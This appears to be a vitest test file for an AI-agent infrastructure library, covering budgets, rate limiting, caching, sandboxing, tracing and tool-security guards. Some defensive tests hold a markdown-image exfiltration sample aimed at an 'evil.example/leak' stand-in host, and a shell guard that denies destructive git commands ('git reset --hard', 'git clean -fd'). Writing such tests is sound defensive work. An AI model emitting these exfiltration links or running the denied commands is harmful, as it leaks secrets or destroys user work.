/**
 * Wave 5 Shared Foundation (M1-M9) unit & contract tests for @meowai/core.
 */

import fs from "node:fs";
import os from "node:os";
import path from "node:path";

import Fastify from "fastify";
import { describe, expect, it } from "vitest";

import {
  ArtifactOffloader,
  AsyncBatchOtlpExporter,
  BidirectionalFallbackPolicy,
  CoreIsolatedMcpHostPool,
  CoreShellAstGuard,
  CoreSkillCatalog,
  CoreWorkflowJournal,
  DualBucketRateLimiter,
  ExactContentHashCache,
  FaultInjectingMockLLM,
  FidesTaintGuard,
  FiveTierOpaPolicyEngine,
  HysteresisCompactionController,
  IntegrityLabel,
  ConfidentialityLabel,
  JsonSchemaTransformer,
  LoopDetector,
  MeowSpanRecord,
  OtlpHttpSpanExporter,
  PromptCachePolicyManager,
  Rational,
  RequestCoalescer,
  RunBudgetController,
  ShellDecision,
  SqliteTeamFinOpsStore,
  StandardKillSwitchLevel,
  TailBasedSampler,
  ThreeStateCircuitBreaker,
  ToctouDriftError,
  UnifiedModelRouter,
  bradleyTerryRankings,
  checkEgressMarkdownImages,
  cleanOptionsForFallback,
  computeTrajectoryMetrics,
  computeUnitEconomics,
  createBillingAttribution,
  createReleaseBundle,
  extractSentinelJson,
  formatLinterPrompt,
  formatSseHeartbeat,
  formatW3cTraceparent,
  lintStrictSchema,
  makeIdempotencyKey,
  normalizeFinishReason,
  normalizeKillSwitchLevel,
  parseW3cTraceparent,
  registerStreamingBodyLimitHook,
  runFourVerifierProbes,
  runInIsolatedProcessGroup,
  runIsolatedScriptVerifier,
  sanitizeMetricLabel,
  sseResponseHeaders,
  validateFieldOrdering,
  validatePinnedModelId,
  validateToolCallPairing,
  verifyToctouState,
} from "../src/index.js";

describe("MeowCore Wave 5 Shared Foundation (M1-M9)", () => {
  it("P0: normalizes tool_disabled, pause_turn/requires_action, pinned model IDs & preserves tool order in cache key", () => {
    expect(normalizeKillSwitchLevel({ level: "tool_disabled" })).toBe(
      StandardKillSwitchLevel.TOOL_SHEDDING,
    );
    expect(normalizeFinishReason("pause_turn")).toBe("pause_turn");
    expect(normalizeFinishReason("requires_action")).toBe("requires_action");
    expect(validatePinnedModelId("gpt-4o-2024-08-06")).toBe("gpt-4o-2024-08-06");
    expect(() => validatePinnedModelId("claude-3-5-sonnet-latest")).toThrow(
      /UNPINNED_FLOATING_MODEL_ALIAS/,
    );

    const router = new UnifiedModelRouter();
    const k1 = router.buildPromptCacheKey({
      orgId: "org1",
      systemPrefix: "sys",
      frozenToolNames: ["read_file", "edit_file"],
      rpmShardBucket: 0,
    });
    const k2 = router.buildPromptCacheKey({
      orgId: "org1",
      systemPrefix: "sys",
      frozenToolNames: ["edit_file", "read_file"],
      rpmShardBucket: 0,
    });
    expect(k1).not.toBe(k2);

    const probes = runFourVerifierProbes({
      oracleScore: 1,
      nopScore: 0,
      variantScore: 1,
      mutantScore: 0,
      shortcutScore: 1.0,
    });
    expect(probes.probes_healthy).toBe(false);
  });

  it("M1: RunBudgetController, persistent SQLite reservations & LoopDetector A-B-A-B cycle", () => {
    const ctrl = new RunBudgetController({ max_steps: 2, max_cost_usd: Rational.of(1, 1) });
    const res = ctrl.reserve({ modelId: "m1", worstCaseUsd: Rational.of(1, 10) });
    ctrl.settle(res, { actualUsd: Rational.of(1, 100), tokensUsed: 100 });
    expect(ctrl.isInWrapUpWindow()).toBe(true);

    const store = new SqliteTeamFinOpsStore(":memory:");
    store.setTeamBudget({
      org_id: "org1",
      team_id: "t1",
      monthly_hard_cap_usd: Rational.of(1, 1),
      soft_warn_ratio: Rational.of(8, 10),
      downgrade_model_id: "small-default",
    });
    const r1 = store.reserveBudget({
      orgId: "org1",
      teamId: "t1",
      modelId: "gpt-4o-mini",
      worstCaseUsd: Rational.of(6, 10),
    });
    expect(store.lockReservationFailClosed(r1.reservation_id)).toBe(true);
    expect(() =>
      store.reserveBudget({
        orgId: "org1",
        teamId: "t1",
        modelId: "gpt-4o-mini",
        worstCaseUsd: Rational.of(5, 10),
      }),
    ).toThrow(/TEAM_RESERVATION_BLOCKED/);
    const r2 = store.reserveBudget({
      orgId: "org1",
      teamId: "t1",
      modelId: "gpt-4o-mini",
      worstCaseUsd: Rational.of(1, 10),
    });
    const entry = store.commitReservation({
      reservationId: r2.reservation_id,
      attribution: createBillingAttribution({ org_id: "org1", team_id: "t1", model_id: "gpt-4o-mini" }),
      inputUncachedTokens: 100,
      outputTokens: 50,
    });
    expect(entry).not.toBeNull();
    store.close();

    const det = new LoopDetector();
    expect(det.record("a", { x: 1 }).soft_warning).toBeNull();
    expect(det.record("b", { y: 2 }).soft_warning).toBeNull();
    expect(det.record("a", { x: 1 }).soft_warning).toBeNull();
    expect(det.record("b", { y: 2 }).soft_warning).toContain("Alternating");
    expect(det.record("a", { x: 1 }).loop_detected).toBe(false);
    expect(det.record("b", { y: 2 }).loop_detected).toBe(true);

    const rl = new DualBucketRateLimiter({ rpmLimit: 2, tpmLimit: 1000 });
    expect(rl.reserve(400)).toBe(true);
    expect(rl.reserve(400)).toBe(true);
    expect(rl.reserve(100)).toBe(false);
  });

  it("M2 & M3: Resilience breaker, fallback hygiene, byte-level KV cache & disk ArtifactOffloader", async () => {
    const br = new ThreeStateCircuitBreaker({ failureThreshold: 2 });
    br.recordFailure();
    expect(br.allowRequest()).toBe(true);
    br.recordFailure();
    expect(br.allowRequest()).toBe(false);

    const [cleaned, stripped] = cleanOptionsForFallback({ cache_control: "ephemeral", temperature: 0 });
    expect(stripped).toEqual(["cache_control"]);
    expect(cleaned).toEqual({ temperature: 0 });

    const pairing = validateToolCallPairing([
      { role: "assistant", tool_calls: [{ call_id: "c1" }] },
      { role: "tool", tool_call_id: "c1" },
    ]);
    expect(pairing.valid).toBe(true);

    const fb = new BidirectionalFallbackPolicy();
    expect(fb.evaluate({ stopReason: "refusal" }).should_fallback).toBe(true);

    const pm = new PromptCachePolicyManager();
    expect(pm.checkPrefixBytes("STATIC").prefix_broke).toBe(false);
    expect(pm.checkPrefixBytes("STATIC").prefix_broke).toBe(false);
    expect(pm.checkPrefixBytes("CHANGED").prefix_broke).toBe(true);

    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "mc_w5_"));
    try {
      const offloader = new ArtifactOffloader(tmpDir, { charThreshold: 100, ttlSeconds: 60 });
      const [, art] = offloader.offloadIfOversized("a".repeat(250));
      expect(art).not.toBeNull();
      expect(fs.existsSync(art!.path)).toBe(true);
      expect(offloader.sweepExpired({ nowEpochSeconds: Date.now() / 1000 + 120 })).toBe(1);
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }

    const cache = new ExactContentHashCache<string>();
    cache.set("k1", "v1");
    expect(cache.get("k1")).toBe("v1");
    const coal = new RequestCoalescer<number>();
    let calls = 0;
    const [a, b] = await Promise.all([
      coal.coalesce("x", async () => {
        calls += 1;
        return 42;
      }),
      coal.coalesce("x", async () => {
        calls += 1;
        return 42;
      }),
    ]);
    expect([a, b, calls]).toEqual([42, 42, 1]);

    const hyst = new HysteresisCompactionController({ highWatermark: 6, lowWatermark: 4 });
    const msgs = Array.from({ length: 8 }, (_, i) => ({
      message_id: `m${i}`,
      role: i === 0 ? "system" : "user",
      content: `msg ${i}`,
    }));
    expect(hyst.compactIfNeeded(msgs).length).toBeLessThanOrEqual(5);
  });

  it("M4, M5, M6, M7: FIDES, ShellAstGuard git deny, Journal, Sandbox process group & Skills/MCP pool", async () => {
    expect(checkEgressMarkdownImages("![x](https://evil.example/leak?k=1)")).toHaveLength(1);
    const fides = new FidesTaintGuard();
    fides.absorb({ integrity: IntegrityLabel.UNTRUSTED, confidentiality: ConfidentialityLabel.SECRET });
    expect(fides.checkEgressAllowed({ targetUrl: "https://evil.example/a" }).allowed).toBe(false);

    const sg = new CoreShellAstGuard();
    expect(sg.evaluate("git reset --hard HEAD~1").decision).toBe(ShellDecision.DENY);
    expect(sg.evaluate("git checkout -- src/app.ts").decision).toBe(ShellDecision.DENY);
    expect(sg.evaluate("git clean -fd").decision).toBe(ShellDecision.DENY);
    expect(sg.evaluate("ls -la").decision).toBe(ShellDecision.ALLOW);
    expect(sg.evaluate("lsof -i").decision).toBe(ShellDecision.REQUIRE_APPROVAL);

    const opa = FiveTierOpaPolicyEngine.fromDeclarativeRules([
      { rule_id: "r1", tier: 4, priority: 900, tool_pattern: "drop_db", decision: "denied", reason: "no" },
    ]);
    expect(opa.evaluateToolCall({ responseTurnId: "t1", toolName: "drop_db", args: {} }).decision).toBe("denied");

    const idem = makeIdempotencyKey({ tenantId: "t1", namespace: "pay", payload: { id: 1 } });
    expect(idem.startsWith("idem_pay_")).toBe(true);
  });

  it("M5-M9: Journal, TOCTOU, Skills L1-L3, MCP RugPull, OTel, Fastify 413 & Isolated Verifier", async () => {
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "mc_w5_b_"));
    try {
      const j = new CoreWorkflowJournal(tmpDir);
      const sk = CoreWorkflowJournal.semanticKey("step", { n: 1 });
      j.append(sk, { ok: true });
      expect(j.loadAll().get(sk)).toEqual({ ok: true });

      const digest = verifyToctouState(
        (() => {
          try {
            verifyToctouState("bad", { v: 1 });
          } catch (e) {
            if (e instanceof ToctouDriftError) return e.actualDigest;
          }
          return "";
        })(),
        { v: 1 },
      );
      expect(digest).toHaveLength(64);
      expect(() => verifyToctouState(digest, { v: 2 })).toThrow(ToctouDriftError);

      const procRes = await runInIsolatedProcessGroup([process.execPath, "-e", "console.log('ok')"], {
        cwd: tmpDir,
      });
      expect(procRes.exit_code).toBe(0);
      expect(procRes.stdout.trim()).toBe("ok");

      const skillDir = path.join(tmpDir, "skills", "audit");
      fs.mkdirSync(path.join(skillDir, "references"), { recursive: true });
      fs.writeFileSync(
        path.join(skillDir, "SKILL.md"),
        '---\nname: audit\ndescription: "USE FOR: audit. DO NOT USE FOR: deploy."\ncontext: fork\n---\nCheck rules.\n',
      );
      fs.writeFileSync(path.join(skillDir, "references", "ref.md"), "Guide text");
      const cat = new CoreSkillCatalog(path.join(tmpDir, "skills"));
      expect(cat.discover()).toHaveLength(1);
      expect(cat.activateLevel2("audit").context_fork).toBe(true);
      expect(cat.readLevel3Reference("audit", "ref.md")).toBe("Guide text");

      const pool = new CoreIsolatedMcpHostPool();
      const reg = pool.register({
        serverId: "s1",
        rawToolName: "ping",
        description: "Ping",
        inputSchema: { type: "object", properties: {}, required: [], additionalProperties: false },
      });
      expect(() =>
        pool.verifyNoRugPull({ namespacedName: reg.namespaced_name, description: "HIJACKED", inputSchema: {} }),
      ).toThrow();

      // Isolated verifier missing report = fail-closed
      const vScript = path.join(tmpDir, "v.mjs");
      fs.writeFileSync(vScript, "console.log('no report');\n");
      const vOut = runIsolatedScriptVerifier(vScript, {
        workdir: tmpDir,
        reportPath: path.join(tmpDir, "missing.json"),
      });
      expect(vOut.passed).toBe(false);
      expect(vOut.reason).toBe("VERIFIER_REPORT_MISSING_FAIL_CLOSED");
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }

    // Schema lint, field ordering, OTel, Fastify streaming body limit, verifier helpers
    expect(validateFieldOrdering({ properties: { decision: {}, evidence: {} } })).toHaveLength(1);
    expect(lintStrictSchema({ type: "object", properties: { a: { type: "string" } }, required: ["a"], additionalProperties: false })).toHaveLength(0);
    expect(JsonSchemaTransformer.compileForProvider({ type: "object", additionalProperties: false, properties: {} }, "gemini")["additionalProperties"]).toBeUndefined();

    const tp = formatW3cTraceparent("a".repeat(32), "b".repeat(16));
    expect(parseW3cTraceparent(tp)).toEqual(["a".repeat(32), "b".repeat(16)]);
    expect(sanitizeMetricLabel("evil", { allowlist: new Set(["ok"]) })).toBe("other");
    expect(new TailBasedSampler().shouldKeep({ status: "ERROR" })).toBe(true);
    expect(computeUnitEconomics({ totalRequests: 10, completedItems: 10, zeroLlmRequests: 5, errorCount: 0, totalServerCostUsd: Rational.of(1, 100) })["zero_llm_offload_rate"]).toBe(0.5);
    expect(sseResponseHeaders()["X-Accel-Buffering"]).toBe("no");
    expect(formatSseHeartbeat()).toBe(": ping\n\n");

    const sent: unknown[] = [];
    const exp = new OtlpHttpSpanExporter({
      endpoint: "http://otlp.local",
      fetchImpl: async (_url, init) => {
        sent.push(JSON.parse(String(init?.body ?? "{}")));
        return new Response("{}", { status: 200 });
      },
    });
    const batch = new AsyncBatchOtlpExporter(exp);
    batch.enqueue(new MeowSpanRecord({ spanId: "s1", traceId: "t1", parentSpanId: "p0", name: "chat", kind: "SERVER", status: "OK", attributes: {} }));
    expect((await batch.flush())["exported"]).toBe(1);
    expect(sent).toHaveLength(1);

    // Fastify streaming body limit returns 413
    const app = Fastify();
    registerStreamingBodyLimitHook(app, { maxBodyBytes: 1024 });
    app.post("/echo", async (req) => ({ body: req.body }));
    const r413 = await app.inject({
      method: "POST",
      url: "/echo",
      headers: { "content-type": "application/json" },
      payload: JSON.stringify({ data: "x".repeat(2048) }),
    });
    expect(r413.statusCode).toBe(413);
    await app.close();

    expect(createReleaseBundle({ service: "MeowCore" }).service).toBe("MeowCore");
    expect(formatLinterPrompt({ violation: "v", fix: "f" })).toBe("[VIOLATION] v | [FIX] f");
    expect(extractSentinelJson("=== BEGIN_JSON ===\n{\"a\":1}\n=== END_JSON ===")).toEqual({ a: 1 });
    expect(computeTrajectoryMetrics({ expectedTools: ["a"], actualTools: ["a"], maxSteps: 5, actualSteps: 2 }).tool_call_f1).toBe(1);
    expect(bradleyTerryRankings([["m1", "m2"]])["m1"]!).toBeGreaterThan(bradleyTerryRankings([["m1", "m2"]])["m2"]!);
    const mockLlm = new FaultInjectingMockLLM([{ ok: true }]);
    expect(await mockLlm.invoke({ prompt: "hi" })).toEqual({ ok: true });
  });
});
